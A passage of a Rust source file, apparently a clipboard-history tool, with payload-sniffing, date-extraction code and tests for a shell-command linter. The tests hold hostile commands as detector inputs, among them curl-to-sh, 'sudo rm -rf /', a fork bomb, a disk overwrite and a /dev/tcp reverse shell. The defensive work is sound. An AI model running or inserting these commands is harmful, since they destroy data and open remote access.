            .cmp(&a.count)
            .then_with(|| a.template.cmp(&b.template))
    });
    top_templates.truncate(32);
    LogCensus {
        scanned_entries: entries.len(),
        log_like_entries,
        total_lines,
        level_counts,
        error_rate: ratio(errors, total_lines),
        top_templates,
        entries_with_bursts,
    }
}

// =====================================================================
// 5. Embedded-payload forensics (sniff, never reveal)
// =====================================================================

/// How an embedded payload was encoded.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum PayloadEncoding {
    Base64,
    Hex,
    DataUri,
}

impl PayloadEncoding {
    pub fn label(self) -> &'static str {
        match self {
            PayloadEncoding::Base64 => "base64",
            PayloadEncoding::Hex => "hex",
            PayloadEncoding::DataUri => "data-uri",
        }
    }
}

/// What the decoded bytes look like. The decoded content
/// itself is never returned by any function in this module.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum PayloadKind {
    Json,
    Xml,
    Html,
    Png,
    Jpeg,
    Gif,
    Pdf,
    Zip,
    Gzip,
    Elf,
    Text,
    Binary,
    Unknown,
}

impl PayloadKind {
    pub fn label(self) -> &'static str {
        match self {
            PayloadKind::Json => "json",
            PayloadKind::Xml => "xml",
            PayloadKind::Html => "html",
            PayloadKind::Png => "png",
            PayloadKind::Jpeg => "jpeg",
            PayloadKind::Gif => "gif",
            PayloadKind::Pdf => "pdf",
            PayloadKind::Zip => "zip",
            PayloadKind::Gzip => "gzip",
            PayloadKind::Elf => "elf",
            PayloadKind::Text => "text",
            PayloadKind::Binary => "binary",
            PayloadKind::Unknown => "unknown",
        }
    }
}

/// One embedded encoded block, described by shape only.
#[derive(Clone, Debug, PartialEq)]
pub struct EmbeddedPayload {
    pub encoding: PayloadEncoding,
    /// Char offset of the block in the scanned text.
    pub offset_chars: usize,
    pub encoded_chars: usize,
    pub decoded_bytes: usize,
    pub kind: PayloadKind,
    /// Shannon entropy of the decoded bytes, bits/byte 0..=8.
    pub entropy_bits: f64,
    /// 1 = plain block; 2 = the decoded text itself holds
    /// another encoded block (bounded, not decoded further
    /// for reporting beyond this count).
    pub layers: usize,
    /// Declared MIME type for data URIs, when present.
    pub declared_mime: Option<String>,
    /// True when the declared MIME disagrees with the sniff.
    pub mime_mismatch: bool,
}

/// Payload-forensics report for one text / entry.
#[derive(Clone, Debug, PartialEq)]
pub struct PayloadReport {
    pub payloads: Vec<EmbeddedPayload>,
    pub truncated: bool,
}

fn base64_value(c: u8) -> Option<u8> {
    match c {
        b'A'..=b'Z' => Some(c - b'A'),
        b'a'..=b'z' => Some(c - b'a' + 26),
        b'0'..=b'9' => Some(c - b'0' + 52),
        b'+' | b'-' => Some(62),
        b'/' | b'_' => Some(63),
        _ => None,
    }
}

/// Bounded base64 decode (standard + URL-safe alphabets,
/// padding optional). `None` on any invalid character.
fn decode_base64_bounded(input: &[u8]) -> Option<Vec<u8>> {
    let mut values: Vec<u8> = Vec::with_capacity(input.len());
    for &c in input {
        if c == b'=' {
            break;
        }
        values.push(base64_value(c)?);
        if values.len() > MAX_PAYLOAD_DECODED_BYTES * 4 / 3 + 8 {
            return None;
        }
    }
    if values.len() < 4 {
        return None;
    }
    let mut out: Vec<u8> = Vec::new();
    for chunk in values.chunks(4) {
        if chunk.len() == 1 {
            return None;
        }
        let acc = chunk.iter().fold(0u32, |a, &v| (a << 6) | u32::from(v));
        let shift = 6 * (4 - chunk.len());
        let acc = acc << shift;
        let bytes = [(acc >> 16) as u8, (acc >> 8) as u8, acc as u8];
        let take = chunk.len() - 1;
        for byte in &bytes[..take] {
            if out.len() >= MAX_PAYLOAD_DECODED_BYTES {
                return Some(out);
            }
            out.push(*byte);
        }
    }
    Some(out)
}

fn decode_hex_bounded(input: &[u8]) -> Option<Vec<u8>> {
    if input.len() % 2 != 0 || input.len() < 8 {
        return None;
    }
    let mut out = Vec::with_capacity(input.len() / 2);
    for pair in input.chunks(2) {
        let hi = (pair[0] as char).to_digit(16)?;
        let lo = (pair[1] as char).to_digit(16)?;
        if out.len() >= MAX_PAYLOAD_DECODED_BYTES {
            break;
        }
        out.push(((hi << 4) | lo) as u8);
    }
    Some(out)
}

fn shannon_entropy(bytes: &[u8]) -> f64 {
    if bytes.is_empty() {
        return 0.0;
    }
    let mut counts = [0usize; 256];
    for &b in bytes {
        counts[b as usize] = counts[b as usize].saturating_add(1);
    }
    let total = bytes.len() as f64;
    let mut entropy = 0.0f64;
    for count in counts.iter().filter(|c| **c > 0) {
        let p = *count as f64 / total;
        entropy -= p * p.log2();
    }
    if entropy.is_finite() {
        entropy.clamp(0.0, 8.0)
    } else {
        0.0
    }
}

fn sniff_payload(bytes: &[u8]) -> PayloadKind {
    if bytes.starts_with(b"\x89PNG\r\n\x1a\n") {
        return PayloadKind::Png;
    }
    if bytes.starts_with(&[0xFF, 0xD8, 0xFF]) {
        return PayloadKind::Jpeg;
    }
    if bytes.starts_with(b"GIF87a") || bytes.starts_with(b"GIF89a") {
        return PayloadKind::Gif;
    }
    if bytes.starts_with(b"%PDF-") {
        return PayloadKind::Pdf;
    }
    if bytes.starts_with(b"PK\x03\x04") || bytes.starts_with(b"PK\x05\x06") {
        return PayloadKind::Zip;
    }
    if bytes.starts_with(&[0x1F, 0x8B]) {
        return PayloadKind::Gzip;
    }
    if bytes.starts_with(b"\x7FELF") {
        return PayloadKind::Elf;
    }
    let text = String::from_utf8_lossy(bytes);
    let trimmed = text.trim_start();
    let lower = lower_capped(trimmed, 256);
    if lower.starts_with("<!doctype html") || lower.starts_with("<html") {
        return PayloadKind::Html;
    }
    if trimmed.starts_with("<?xml") || (trimmed.starts_with('<') && trimmed.contains('>')) {
        return PayloadKind::Xml;
    }
    if (trimmed.starts_with('{') && trimmed.trim_end().ends_with('}'))
        || (trimmed.starts_with('[') && trimmed.trim_end().ends_with(']'))
    {
        return PayloadKind::Json;
    }
    let printable = bytes
        .iter()
        .filter(|b| matches!(b, 0x09 | 0x0A | 0x0D | 0x20..=0x7E) || **b >= 0x80)
        .count();
    if !bytes.is_empty() && ratio(printable, bytes.len()) > 0.95 {
        return PayloadKind::Text;
    }
    if bytes.is_empty() {
        PayloadKind::Unknown
    } else {
        PayloadKind::Binary
    }
}

fn mime_matches_kind(mime: &str, kind: PayloadKind) -> bool {
    let mime = mime.to_ascii_lowercase();
    match kind {
        PayloadKind::Png => mime == "image/png",
        PayloadKind::Jpeg => mime == "image/jpeg",
        PayloadKind::Gif => mime == "image/gif",
        PayloadKind::Pdf => mime == "application/pdf",
        PayloadKind::Zip => mime.contains("zip"),
        PayloadKind::Gzip => mime.contains("gzip"),
        PayloadKind::Json => mime.contains("json"),
        PayloadKind::Xml => mime.contains("xml"),
        PayloadKind::Html => mime.contains("html"),
        PayloadKind::Text => mime.starts_with("text/"),
        PayloadKind::Elf | PayloadKind::Binary | PayloadKind::Unknown => {
            mime == "application/octet-stream"
        }
    }
}

/// Describe decoded bytes, or `None` when the decoded form
/// looks sensitive (dropped silently: no count, no shape --
/// an encoded secret must not become an oracle).
fn describe_payload(
    encoding: PayloadEncoding,
    offset_chars: usize,
    encoded_chars: usize,
    decoded: &[u8],
    declared_mime: Option<String>,
) -> Option<EmbeddedPayload> {
    if decoded.is_empty() {
        return None;
    }
    let as_text = String::from_utf8_lossy(decoded);
    if looks_sensitive(&as_text) {
        return None;
    }
    let kind = sniff_payload(decoded);
    // Nested layer: decoded text holding another long
    // base64/hex run.
    let layers = if kind == PayloadKind::Text || kind == PayloadKind::Json {
        let nested = find_encoded_runs(&as_text)
            .into_iter()
            .any(|(_, run)| run.len() >= 40);
        if nested {
            2
        } else {
            1
        }
    } else {
        1
    };
    let mime_mismatch = declared_mime
        .as_deref()
        .map(|mime| !mime_matches_kind(mime, kind))
        .unwrap_or(false);
    Some(EmbeddedPayload {
        encoding,
        offset_chars,
        encoded_chars,
        decoded_bytes: decoded.len(),
        kind,
        entropy_bits: shannon_entropy(decoded),
        layers,
        declared_mime,
        mime_mismatch,
    })
}

/// Runs of base64/hex alphabet characters, as (char offset,
/// run). Whitespace breaks runs (PEM-style wrapped blocks
/// are reassembled by the caller when lines align).
fn find_encoded_runs(text: &str) -> Vec<(usize, String)> {
    let mut runs: Vec<(usize, String)> = Vec::new();
    let mut current = String::new();
    let mut start = 0usize;
    for (i, c) in text.chars().enumerate() {
        if c.is_ascii_alphanumeric() || matches!(c, '+' | '/' | '=' | '-' | '_') {
            if current.is_empty() {
                start = i;
            }
            if current.len() < MAX_PAYLOAD_DECODED_BYTES * 2 {
                current.push(c);
            }
        } else {
            if current.len() >= 40 {
                runs.push((start, std::mem::take(&mut current)));
            } else {
                current.clear();
            }
        }
        if runs.len() >= 256 {
            break;
        }
    }
    if current.len() >= 40 && runs.len() < 256 {
        runs.push((start, current));
    }
    runs
}

fn is_hex_run(run: &str) -> bool {
    run.len() >= 64
        && run.len() % 2 == 0
        && run.chars().all(|c| c.is_ascii_hexdigit())
        && run.chars().any(|c| c.is_ascii_digit())
        && run.chars().any(|c| matches!(c, 'a'..='f' | 'A'..='F'))
}

/// Find and sniff embedded encoded blocks in text. Decoded
/// content is never returned; sensitive-looking decodings
/// are dropped silently. Sensitive-looking input refused.
pub fn scan_payloads_text(text: &str) -> Result<PayloadReport, String> {
    check_text(text)?;
    let mut payloads: Vec<EmbeddedPayload> = Vec::new();
    let mut truncated = false;
    let lower = lower_capped(text, MAX_LEAP16_SCAN_BYTES);
    // Data URIs first; remember their spans so the bare-run
    // scan does not double-report the same block.
    let mut claimed: Vec<(usize, usize)> = Vec::new();
    let mut search_from = 0usize;
    while let Some(pos) = lower[search_from..].find("data:") {
        let start = search_from + pos;
        let rest = &text[start..];
        let Some(comma) = rest.find(',') else { break };
        if comma > 128 {
            search_from = start + 5;
            continue;
        }
        let header = &rest[5..comma];
        let header_lower = header.to_ascii_lowercase();
        let payload_text: String = rest[comma + 1..]
            .chars()
            .take_while(|c| {
                c.is_ascii_alphanumeric() || matches!(c, '+' | '/' | '=' | '-' | '_' | '%')
            })
            .take(MAX_PAYLOAD_DECODED_BYTES * 2)
            .collect();
        let end_chars = text[..start].chars().count()
            + rest[..comma + 1].chars().count()
            + payload_text.chars().count();
        claimed.push((text[..start].chars().count(), end_chars));
        if header_lower.contains("base64") && payload_text.len() >= 16 {
            if let Some(decoded) = decode_base64_bounded(payload_text.as_bytes()) {
                let mime = header
                    .split(';')
                    .next()
                    .map(|m| truncate_chars(m.trim(), 64))
                    .filter(|m| !m.is_empty());
                if let Some(payload) = describe_payload(
                    PayloadEncoding::DataUri,
                    text[..start].chars().count(),
                    payload_text.chars().count(),
                    &decoded,
                    mime,
                ) {
                    if payloads.len() < MAX_LEAP16_LISTED {
                        payloads.push(payload);
                    } else {
                        truncated = true;
                    }
                }
            }
        }
        search_from = start + comma + 1 + payload_text.len().max(1);
        if search_from >= lower.len() {
            break;
        }
    }
    // Bare base64 / hex runs outside data URIs.
    for (offset, run) in find_encoded_runs(text) {
        if claimed
            .iter()
            .any(|(from, to)| offset >= *from && offset < *to)
        {
            continue;
        }
        // A run that is one long ordinary word (letters
        // only, no digits/symbols) is prose, not a payload.
        let has_digit = run.chars().any(|c| c.is_ascii_digit());
        let has_symbol = run
            .chars()
            .any(|c| matches!(c, '+' | '/' | '=' | '-' | '_'));
        if !has_digit && !has_symbol {
            continue;
        }
        let (encoding, decoded) = if is_hex_run(&run) {
            (PayloadEncoding::Hex, decode_hex_bounded(run.as_bytes()))
        } else {
            (
                PayloadEncoding::Base64,
                decode_base64_bounded(run.as_bytes()),
            )
        };
        let Some(decoded) = decoded else { continue };
        // Random prose tokens decode to noise; require a
        // recognisable sniff or high printable share, which
        // describe/sniff already separates as Binary -- only
        // keep Binary when entropy suggests real data and
        // the block is long.
        let kind = sniff_payload(&decoded);
        if kind == PayloadKind::Binary && run.len() < 120 {
            continue;
        }
        if let Some(payload) =
            describe_payload(encoding, offset, run.chars().count(), &decoded, None)
        {
            if payloads.len() < MAX_LEAP16_LISTED {
                payloads.push(payload);
            } else {
                truncated = true;
            }
        }
    }
    payloads.sort_by_key(|p| p.offset_chars);
    Ok(PayloadReport {
        payloads,
        truncated,
    })
}

/// Payload forensics for one entry; sensitive refused.
pub fn scan_payloads_entry(entry: &Entry) -> Result<PayloadReport, String> {
    check_entry(entry)?;
    scan_payloads_text(&entry.text)
}

/// History-wide payload census (shapes only).
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct PayloadCensus {
    pub scanned_entries: usize,
    pub entries_with_payloads: usize,
    pub total_payloads: usize,
    pub by_kind: Vec<(PayloadKind, usize)>,
    pub nested_payloads: usize,
    pub mime_mismatches: usize,
}

pub fn payload_census_history(history: &History) -> PayloadCensus {
    let entries = visible_entries(history);
    let mut entries_with_payloads = 0usize;
    let mut total_payloads = 0usize;
    let mut nested_payloads = 0usize;
    let mut mime_mismatches = 0usize;
    let mut counts: HashMap<&'static str, (PayloadKind, usize)> = HashMap::new();
    for entry in &entries {
        if entry.text.len() > MAX_LEAP16_SCAN_BYTES {
            continue;
        }
        let Ok(report) = scan_payloads_text(&entry.text) else {
            continue;
        };
        if !report.payloads.is_empty() {
            entries_with_payloads = entries_with_payloads.saturating_add(1);
        }
        for payload in &report.payloads {
            total_payloads = total_payloads.saturating_add(1);
            if payload.layers > 1 {
                nested_payloads = nested_payloads.saturating_add(1);
            }
            if payload.mime_mismatch {
                mime_mismatches = mime_mismatches.saturating_add(1);
            }
            let slot = counts
                .entry(payload.kind.label())
                .or_insert((payload.kind, 0));
            slot.1 = slot.1.saturating_add(1);
        }
    }
    let mut by_kind: Vec<(PayloadKind, usize)> = counts.into_values().collect();
    by_kind.sort_by(|a, b| b.1.cmp(&a.1).then_with(|| a.0.label().cmp(b.0.label())));
    PayloadCensus {
        scanned_entries: entries.len(),
        entries_with_payloads,
        total_payloads,
        by_kind,
        nested_payloads,
        mime_mismatches,
    }
}

// =====================================================================
// 6. Date-mention extraction + history agenda
// =====================================================================

/// How a date mention was expressed.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum MentionKind {
    AbsoluteDate,
    DateTime,
    RelativeDay,
    RelativeOffset,
    Weekday,
    TimeOnly,
}

impl MentionKind {
    pub fn label(self) -> &'static str {
        match self {
            MentionKind::AbsoluteDate => "absolute-date",
            MentionKind::DateTime => "date-time",
            MentionKind::RelativeDay => "relative-day",
            MentionKind::RelativeOffset => "relative-offset",
            MentionKind::Weekday => "weekday",
            MentionKind::TimeOnly => "time-only",
        }
    }
}

/// One date/time mention resolved against a reference
/// instant. `label` is the matched text (capped); the entry
/// it came from was non-sensitive by construction.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct DateMention {
    pub epoch_secs: i64,
    pub kind: MentionKind,
    pub label: String,
    pub overdue: bool,
    /// Whole days from the reference day (negative = past).
    pub in_days: i64,
}

/// One agenda row: a mention plus its entry id.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct AgendaItem {
    pub entry_id: u64,
    pub mention: DateMention,
}

/// History agenda: every date mention in non-sensitive
/// entries, soonest first.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct AgendaReport {
    pub scanned_entries: usize,
    pub total_mentions: usize,
    pub overdue: usize,
    pub upcoming: usize,
    pub items: Vec<AgendaItem>,
    pub truncated: bool,
}

fn start_of_day(epoch: i64) -> i64 {
    epoch.div_euclid(86_400).saturating_mul(86_400)
}

fn make_mention(epoch_secs: i64, kind: MentionKind, label: &str, now: i64) -> DateMention {
    DateMention {
        epoch_secs,
        kind,
        label: truncate_chars(label.trim(), 48),
        overdue: epoch_secs < now,
        in_days: start_of_day(epoch_secs)
            .saturating_sub(start_of_day(now))
            .div_euclid(86_400),
    }
}

/// Split text into word tokens with their char offsets,
/// keeping `-`, `/`, `:` and `,` inside tokens when flanked
/// by digits/letters (dates, times).
fn word_tokens(text: &str) -> Vec<String> {
    let mut tokens: Vec<String> = Vec::new();
    let mut current = String::new();
    for c in text.chars() {
        if c.is_alphanumeric() || matches!(c, '-' | '/' | ':' | '.' | ',') {
            if current.len() < 64 {
                current.push(c);
            }
        } else if !current.is_empty() {
            tokens.push(std::mem::take(&mut current));
            if tokens.len() >= 4096 {
                return tokens;
            }
        }
    }
    if !current.is_empty() && tokens.len() < 4096 {
        tokens.push(current);
    }
    tokens
        .into_iter()
        .map(|t| t.trim_matches(|c| matches!(c, '.' | ',')).to_string())
        .filter(|t| !t.is_empty())
        .collect()
}

fn parse_time_token(token: &str) -> Option<(u32, u32, u32)> {
    let mut parts = token.split(':');
    let hour: u32 = parts.next()?.parse().ok()?;
    let minute: u32 = parts.next()?.parse().ok()?;
    let second: u32 = match parts.next() {
        Some(s) => s.parse().ok()?,
        None => 0,
    };
    if parts.next().is_some() || hour > 23 || minute > 59 || second > 60 {
        return None;
    }
    // Require zero-padded-ish HH:MM shape so ratios and
    // version strings do not become times.
    if token.len() < 4 {
        return None;
    }
    Some((hour, minute, second))
}

/// Extract every recognisable date/time mention from text,
/// resolved against `now` (epoch seconds, UTC-naive).
/// Sensitive-looking input is refused.
pub fn extract_date_mentions_text(text: &str, now: i64) -> Result<Vec<DateMention>, String> {
    check_text(text)?;
    let tokens = word_tokens(text);
    let lower: Vec<String> = tokens.iter().map(|t| t.to_ascii_lowercase()).collect();
    let mut mentions: Vec<DateMention> = Vec::new();
    let today = start_of_day(now);
    let mut i = 0usize;
    let push = |mentions: &mut Vec<DateMention>, mention: DateMention| {
        if mentions.len() < MAX_LEAP16_LISTED
            && !mentions
                .iter()
                .any(|m| m.epoch_secs == mention.epoch_secs && m.label == mention.label)
        {
            mentions.push(mention);
        }
    };
    while i < tokens.len() {
        let token = &tokens[i];
        let word = lower[i].as_str();
        // ISO date, optionally followed by a time token.
        if let Some((epoch, _)) = parse_iso_prefix(token) {
            if token.len() == 10 {
                if let Some((h, m, s)) = lower.get(i + 1).and_then(|t| parse_time_token(t)) {
                    let at = epoch
                        .saturating_add(i64::from(h) * 3_600 + i64::from(m) * 60 + i64::from(s));
                    push(
                        &mut mentions,
                        make_mention(
                            at,
                            MentionKind::DateTime,
                            &format!("{token} {}", tokens[i + 1]),
                            now,
                        ),
                    );
                    i += 2;
                    continue;
                }
                push(
                    &mut mentions,
                    make_mention(epoch, MentionKind::AbsoluteDate, token, now),
                );
                i += 1;
                continue;
            }
            if token.len() >= 16 {
                push(
                    &mut mentions,
                    make_mention(epoch, MentionKind::DateTime, token, now),
                );
                i += 1;
                continue;
            }
        }
        // "12 Jan 2026" / "Jan 12, 2026" (comma trimmed by
        // the tokeniser).
        let named = if i + 2 < tokens.len() {
            if let (Ok(day), Some(month), Ok(year)) = (
                token.parse::<u32>(),
                month_from_name(&lower[i + 1]),
                tokens[i + 2].parse::<i64>(),
            ) {
                epoch_from_civil(year, month, day, 0, 0, 0)
                    .map(|e| (e, format!("{} {} {}", token, tokens[i + 1], tokens[i + 2])))
            } else if let (Some(month), Ok(day), Ok(year)) = (
                month_from_name(word),
                tokens[i + 1].parse::<u32>(),
                tokens[i + 2].parse::<i64>(),
            ) {
                epoch_from_civil(year, month, day, 0, 0, 0)
                    .map(|e| (e, format!("{} {} {}", token, tokens[i + 1], tokens[i + 2])))
            } else {
                None
            }
        } else {
            None
        };
        if let Some((epoch, label)) = named {
            push(
                &mut mentions,
                make_mention(epoch, MentionKind::AbsoluteDate, &label, now),
            );
            i += 3;
            continue;
        }
        // Relative day words.
        let relative_day = match word {
            "today" => Some(0i64),
            "tomorrow" => Some(1),
            "yesterday" => Some(-1),
            _ => None,
        };
        if let Some(offset) = relative_day {
            push(
                &mut mentions,
                make_mention(
                    today.saturating_add(offset.saturating_mul(86_400)),
                    MentionKind::RelativeDay,
                    token,
                    now,
                ),
            );
            i += 1;
            continue;
        }
        // "in N days/weeks/hours", "N days ago", "next/last
        // <weekday>", bare weekday (next occurrence, today
        // counts as next week when it is that weekday? No:
        // bare weekday means the coming one, today included
        // only when qualified with "this").
        if word == "in" && i + 2 < tokens.len() {
            if let Ok(n) = tokens[i + 1].parse::<i64>() {
                let unit_secs = match lower[i + 2].as_str() {
                    "hour" | "hours" => Some(3_600i64),
                    "day" | "days" => Some(86_400),
                    "week" | "weeks" => Some(604_800),
                    _ => None,
                };
                if let Some(unit) = unit_secs {
                    if (0..=36_500).contains(&n) {
                        push(
                            &mut mentions,
                            make_mention(
                                now.saturating_add(n.saturating_mul(unit)),
                                MentionKind::RelativeOffset,
                                &format!("{} {} {}", token, tokens[i + 1], tokens[i + 2]),
                                now,
                            ),
                        );
                        i += 3;
                        continue;
                    }
                }
            }
        }
        if i + 2 < tokens.len() && lower[i + 2] == "ago" {
            if let Ok(n) = token.parse::<i64>() {
                let unit_secs = match lower[i + 1].as_str() {
                    "hour" | "hours" => Some(3_600i64),
                    "day" | "days" => Some(86_400),
                    "week" | "weeks" => Some(604_800),
                    _ => None,
                };
                if let Some(unit) = unit_secs {
                    if (0..=36_500).contains(&n) {
                        push(
                            &mut mentions,
                            make_mention(
                                now.saturating_sub(n.saturating_mul(unit)),
                                MentionKind::RelativeOffset,
                                &format!("{} {} {}", token, tokens[i + 1], tokens[i + 2]),
                                now,
                            ),
                        );
                        i += 3;
                        continue;
                    }
                }
            }
        }
        if matches!(word, "next" | "last" | "this") && i + 1 < tokens.len() {
            if let Some(target) = WEEKDAY_NAMES.iter().position(|d| *d == lower[i + 1]) {
                let today_wd = weekday_of_epoch_day(today.div_euclid(86_400));
                let delta: i64 = match word {
                    "next" => {
                        let d = (target + 7 - today_wd) % 7;
                        if d == 0 {
                            7
                        } else {
                            d as i64
                        }
                    }
                    "last" => {
                        let d = (today_wd + 7 - target) % 7;
                        if d == 0 {
                            -7
                        } else {
                            -(d as i64)
                        }
                    }
                    _ => ((target + 7 - today_wd) % 7) as i64,
                };
                push(
                    &mut mentions,
                    make_mention(
                        today.saturating_add(delta.saturating_mul(86_400)),
                        MentionKind::Weekday,
                        &format!("{token} {}", tokens[i + 1]),
                        now,
                    ),
                );
                i += 2;
                continue;
            }
        }
        // Bare time HH:MM (today).
        if token.contains(':') {
            if let Some((h, m, s)) = parse_time_token(token) {
                push(
                    &mut mentions,
                    make_mention(
                        today.saturating_add(
                            i64::from(h) * 3_600 + i64::from(m) * 60 + i64::from(s),
                        ),
                        MentionKind::TimeOnly,
                        token,
                        now,
                    ),
                );
                i += 1;
                continue;
            }
        }
        i += 1;
    }
    mentions.sort_by_key(|m| m.epoch_secs);
    Ok(mentions)
}

/// Date mentions in one entry; sensitive entries refused.
pub fn extract_date_mentions_entry(entry: &Entry, now: i64) -> Result<Vec<DateMention>, String> {
    check_entry(entry)?;
    extract_date_mentions_text(&entry.text, now)
}

/// Agenda over non-sensitive history, soonest first.
/// `limit` bounds listed items (1..=MAX_LEAP16_LISTED).
/// Sensitive entries are excluded and never counted.
pub fn agenda_history(history: &History, now: i64, limit: usize) -> Result<AgendaReport, String> {
    if limit == 0 || limit > MAX_LEAP16_LISTED {
        return Err(format!("limit must be 1..={MAX_LEAP16_LISTED}"));
    }
    let entries = visible_entries(history);
    let mut items: Vec<AgendaItem> = Vec::new();
    for entry in &entries {
        if entry.text.len() > MAX_LEAP16_SCAN_BYTES {
            continue;
        }
        let Ok(mentions) = extract_date_mentions_text(&entry.text, now) else {
            continue;
        };
        for mention in mentions {
            items.push(AgendaItem {
                entry_id: entry.id,
                mention,
            });
        }
    }
    items.sort_by(|a, b| {
        a.mention
            .epoch_secs
            .cmp(&b.mention.epoch_secs)
            .then_with(|| a.entry_id.cmp(&b.entry_id))
    });
    let total_mentions = items.len();
    let overdue = items.iter().filter(|item| item.mention.overdue).count();
    let truncated = items.len() > limit;
    items.truncate(limit);
    Ok(AgendaReport {
        scanned_entries: entries.len(),
        total_mentions,
        overdue,
        upcoming: total_mentions.saturating_sub(overdue),
        items,
        truncated,
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::model::classify;

    /// Monday 2026-12-14 10:00 UTC.
    const MON_10: i64 = 1_797_242_400;
    const DAY: i64 = 86_400;
    const SECRET: &str = "password: hunter2secret";

    fn entry(id: u64, text: &str, created_unix: i64) -> Entry {
        Entry {
            id,
            text: text.to_string(),
            kind: classify(text),
            pinned: false,
            created_unix,
            source: Source::Manual,
            sensitive: looks_sensitive(text),
            copy_count: 0,
        }
    }

    fn history(entries: Vec<Entry>) -> History {
        let mut history = History::new(10_000);
        history.entries = entries;
        history
    }

    fn secret_entry(id: u64, created_unix: i64) -> Entry {
        let mut e = entry(id, SECRET, created_unix);
        // Cleared flag: re-detection must still withhold it.
        e.sensitive = false;
        e
    }

    fn kinds(report: &ShellLintReport) -> Vec<ShellFindingKind> {
        report.findings.iter().map(|f| f.kind).collect()
    }

    // --- Shell lint ---

    #[test]
    fn shell_curl_pipe_to_shell_blocks() {
        let report = shell_lint_text("curl -fsSL https://example.com/install.sh | sh").unwrap();
        assert_eq!(report.verdict, ShellVerdict::Block);
        assert!(kinds(&report).contains(&ShellFindingKind::PipeToShell));
        assert!(kinds(&report).contains(&ShellFindingKind::Downloader));
        assert_eq!(report.segments.len(), 2);
        assert_eq!(report.segments[0].program, "curl");
        assert_eq!(report.segments[1].program, "sh");
        assert_eq!(report.segments[0].pipeline, report.segments[1].pipeline);
        assert!(report.risk_score >= 80);
    }

    #[test]
    fn shell_argument_text_never_reported() {
        let report =
            shell_lint_text("curl https://example.com/verysecretpath --output /tmp/x | bash")
                .unwrap();
        let debug = format!("{report:?}");
        assert!(!debug.contains("verysecretpath"));
        assert!(!debug.contains("example.com"));
    }

    #[test]
    fn shell_sudo_rm_root_is_critical() {
        let report = shell_lint_text("sudo rm -rf /").unwrap();
        assert_eq!(report.verdict, ShellVerdict::Block);
        assert!(kinds(&report).contains(&ShellFindingKind::DestructiveRemove));
        assert!(kinds(&report).contains(&ShellFindingKind::PrivilegeEscalation));
        assert_eq!(report.segments[0].program, "rm");
        assert!(report.segments[0].elevated);
    }

    #[test]
    fn shell_decode_exec_and_friends() {
        let report = shell_lint_text("echo aGVsbG8= | base64 -d | bash").unwrap();
        assert!(kinds(&report).contains(&ShellFindingKind::DecodeExec));
        assert_eq!(report.verdict, ShellVerdict::Block);
        let report = shell_lint_text("openssl enc -base64 -d -in x | sh").unwrap();
        assert!(kinds(&report).contains(&ShellFindingKind::DecodeExec));
    }

    #[test]
    fn shell_benign_commands_have_no_findings() {
        for cmd in [
            "ls -la",
            "echo hello world",
            "git status",
            "cargo test --offline",
        ] {
            let report = shell_lint_text(cmd).unwrap();
            assert_eq!(report.verdict, ShellVerdict::NoFindings, "{cmd}");
            assert_eq!(report.risk_score, 0, "{cmd}");
        }
    }

    #[test]
    fn shell_quoted_operators_are_not_operators() {
        let report = shell_lint_text("echo \"a | sh; rm -rf /\"").unwrap();
        assert_eq!(report.segments.len(), 1);
        assert_eq!(report.quoted_args, 1);
        assert!(!kinds(&report).contains(&ShellFindingKind::PipeToShell));
        assert!(!kinds(&report).contains(&ShellFindingKind::DestructiveRemove));
    }

    #[test]
    fn shell_recognises_danger_shapes() {
        let cases: &[(&str, ShellFindingKind)] = &[
            (":(){ :|:& };:", ShellFindingKind::ForkBomb),
            (
                "dd if=/dev/zero of=/dev/sda bs=1M",
                ShellFindingKind::DiskOverwrite,
            ),
            ("chmod 777 /tmp/file", ShellFindingKind::WorldWritableChmod),
            ("nc -lvp 4444", ShellFindingKind::NetworkListener),
            (
                "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
                ShellFindingKind::ReverseShell,
            ),
            ("history -c", ShellFindingKind::HistoryTamper),
            (
                "curl -k https://example.com",
                ShellFindingKind::InsecureDownload,
            ),
            (
                "echo x > /etc/cron.d/job",
                ShellFindingKind::RedirectToSystemPath,
            ),
            ("rm -rf ./build", ShellFindingKind::RecursiveForceRemove),
            (
                "eval \"$(curl https://example.com/x)\"",
                ShellFindingKind::DynamicEval,
            ),
        ];
        for (cmd, kind) in cases {
            let report = shell_lint_text(cmd).unwrap();
            assert!(kinds(&report).contains(kind), "{cmd}: {:?}", kinds(&report));
        }
    }

    #[test]
    fn shell_structure_counts() {
        let report = shell_lint_text("FOO=bar make build && ./run.sh > out.log 2>&1 &").unwrap();
        assert_eq!(report.segments[0].env_assignments, 1);
        assert_eq!(report.segments[0].program, "make");
        assert!(kinds(&report).contains(&ShellFindingKind::ChainedCommands));
        assert!(kinds(&report).contains(&ShellFindingKind::BackgroundJob));
        assert!(report.total_redirects >= 1);
        let report = shell_lint_text("echo $(date) and `whoami`").unwrap();
        assert_eq!(report.substitutions, 2);
        assert!(kinds(&report).contains(&ShellFindingKind::CommandSubstitution));
    }

    #[test]
    fn shell_sensitive_refused_and_excluded() {
        assert!(shell_lint_text(SECRET).is_err());
        assert!(shell_lint_entry(&secret_entry(9, MON_10)).is_err());
        let h = history(vec![
            entry(1, "curl https://example.com/x | sh", MON_10),
            secret_entry(2, MON_10),
            entry(3, "ls -la", MON_10),
        ]);
        let report = shell_lint_history(&h, 10).unwrap();
        assert_eq!(report.scanned, 2);
        assert_eq!(report.flagged, 1);
        assert_eq!(report.blocked, 1);
        assert_eq!(report.hits[0].id, 1);
        assert!(shell_lint_history(&h, 0).is_err());
    }

    #[test]
    fn shell_hostile_input_does_not_panic() {
        for text in [
            "",
            "\"unterminated",
            "'unterminated",
            "||||&&&&;;;;",
            "$($(($((",
            "echo \\",
            "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
            "🦀 | 🦀 && 🦀",
            "> > > >",
            "sudo",
        ] {
            let _ = shell_lint_text(text).unwrap();
        }
        assert!(shell_lint_text(&"x".repeat(MAX_LEAP16_SCAN_BYTES + 1)).is_err());
    }

    // --- Links ---

    #[test]
    fn links_canonicalise_and_dedupe() {
